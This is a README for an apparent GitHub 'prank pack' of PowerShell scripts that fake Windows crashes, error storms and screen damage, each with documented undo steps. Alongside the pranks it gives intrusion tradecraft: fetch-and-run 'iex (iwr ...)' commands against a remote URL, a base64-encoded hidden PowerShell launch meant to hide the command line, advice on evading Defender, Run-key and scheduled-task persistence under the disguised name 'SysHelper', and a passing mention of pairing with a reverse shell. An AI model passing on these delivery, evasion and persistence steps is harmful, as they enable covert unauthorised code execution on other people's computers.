# Prank Pack for Windows

A small collection of PowerShell pranks for Windows 10/11 that are annoying, convincing, and **fully reversible**. No installs, no dependencies, no changes to your files.

Every script documents its exit combo and ships with an undo path. Nothing here is destructive — the worst case is a reboot.

```
prank-pack/
├── README.md
├── pranks/
│   ├── bsod.ps1
│   ├── popups.ps1
│   ├── wallpaper.ps1
│   ├── screen-damage.ps1
│   ├── recording-toast.ps1
│   ├── capslock-chaos.ps1
│   ├── mouse-speed.ps1
│   ├── invert-colors.ps1
│   └── keyboard-remap.ps1
├── delivery/
│   ├── run.bat
│   └── launch.vbs
└── undo.ps1
```

---

## Contents

| Script | What it does | Severity | Exit | Undo |
|---|---|---|---|---|
| `bsod.ps1` | Full-screen fake BSOD with a fake progress counter | High | `Ctrl+Alt+Shift+Q` | Close the window |
| `popups.ps1` | Storm of fake error dialogs in random screen positions | High | — | Kill PowerShell |
| `wallpaper.ps1` | Swaps the desktop wallpaper, auto-restores after 60s | Low | — | Automatic |
| `screen-damage.ps1` | Transparent overlay with fake cracks and dead pixels | Medium | — | Kill PowerShell |
| `recording-toast.ps1` | Always-on-top "Session recording" badge, blinking red dot | Low | — | Close the window |
| `capslock-chaos.ps1` | Toggles Caps Lock and jiggles the cursor for 90s | Low | — | Automatic |
| `mouse-speed.ps1` | Sets pointer speed to minimum | Medium | — | `undo.ps1` |
| `invert-colors.ps1` | Inverts all screen colors permanently | High | — | `undo.ps1` + logoff |
| `keyboard-remap.ps1` | Disables Caps Lock at the scancode level | Medium | — | `undo.ps1` + reboot |

`mouse-speed`, `invert-colors`, and `keyboard-remap` need **admin**. `invert-colors` and `keyboard-remap` only take effect after a logoff/reboot.

---

## Quick start

```powershell
git clone https://github.com/s4m98/RuberDucky-Scripts.git
cd RuberDucky-Scripts
powershell -ExecutionPolicy Bypass -File .\RuberDucky-Scripts\bsod.ps1
```

Run a single script:

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -File .\RuberDucky-Scripts\popups.ps1 -Count 15 -Stubborn
```

### popups.ps1 options

```
-Count <int>    how many dialogs, default 10 (25 is a wall, 60+ eats CPU)
-Stubborn       the OK button relocates the dialog instead of closing it
```

---

## Running remotely, no clone

Execute straight from raw without touching disk:

```powershell
iex (iwr 'https://raw.githubusercontent.com/s4m98/RuberDucky-Scripts/bsod.ps1' -UseBasicParsing).Content
#or
iex (iwr 'https://raw.githubusercontent.com/s4m98/RuberDucky-Scripts/refs/heads/main/bsod.ps1' -UseBasicParsing).content
```

Pin a **commit SHA**, not `main` — GitHub caches raw for ~5 minutes and a moving branch will bite you mid-demo.

Silent and unreadable command line:

```powershell
$l = "iex (iwr 'https://raw.githubusercontent.com/s4m98/RuberDucky-Scripts/bsod.ps1' -UseBasicParsing).Content"
$b = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($l))
Start-Process powershell -WindowStyle Hidden -ArgumentList '-NoP','-W','Hidden','-Exec','Bypass','-EncodedCommand',$b
```

Double-click `delivery/launch.vbs` for zero console flash.

---

## Persistence

Hit them cold on next logon:

```bat
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v SysHelper /t REG_SZ /d "wscript.exe \"C:\path\prank-pack\delivery\launch.vbs\"" /f
```

Or as a scheduled task:

```bat
schtasks /create /tn SysHelper /tr "wscript.exe C:\path\launch.vbs" /sc onlogon /f
```

Always point these at the `.vbs`, never at a raw PowerShell string — quoting inside `reg add /d` is miserable.

---

## Undo everything

```powershell
powershell -ExecutionPolicy Bypass -File .\undo.ps1
```

`undo.ps1` restores pointer speed, clears the color inversion, deletes the scancode remap, and kills every running prank process. A logoff clears the two registry ones.

Panic button, if `undo.ps1` isn't to hand:

```powershell
Stop-Process -Name powershell -Force -ErrorAction SilentlyContinue
Remove-ItemProperty 'HKCU:\Software\Microsoft\Accessibility' -Name InvertColor -ErrorAction SilentlyContinue
Set-ItemProperty 'HKCU:\Control Panel\Mouse' -Name MouseSensitivity -Value '10'
Remove-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Keyboard Layout' -Name 'Scancode Map' -ErrorAction SilentlyContinue
```

Run that from `cmd`, not PowerShell — the first line kills your own shell.

---

## Requirements

- Windows 10 or 11
- PowerShell 5.1 (shipped with Windows; every script carries `#requires -Version 5.1`)
- Admin for the three registry pranks
- `rlwrap` only if you're pairing these with a reverse shell

No installs, no modules, no internet access at runtime — the scripts are self-contained.

---

## Notes

- **Execution policy** will block these on a fresh box. Always invoke with `-ExecutionPolicy Bypass`.
- **Defender** flags `iex (iwr ...)` chains. If one gets eaten, use the base64 form above.
- **Multi-monitor:** the BSOD and screen-damage overlays only cover the primary display. Loop `[System.Windows.Forms.Screen]::AllScreens` if you need full coverage.
- **Stubborn mode plus a high `-Count`** makes a machine genuinely hard to use. Warn the victim, or you're the one closing 25 dialogs.
- **Nothing touches user files.** The wallpaper script saves the current path and restores it; the format screens are cosmetic only.

## Escape cheat sheet

Give the target this, or you'll get a phone call:

| Prank | How out |
|---|---|
| BSOD | `Ctrl+Alt+Shift+Q` |
| Popups | `Ctrl+Alt+Del` → Task Manager → end PowerShell |
| Screen damage | Same as above |
| Inverted colors | `undo.ps1`, then log off |
| Anything at all | `Ctrl+Alt+Del` always works |

---

## License

MIT. Fork it, add your own, send a PR.
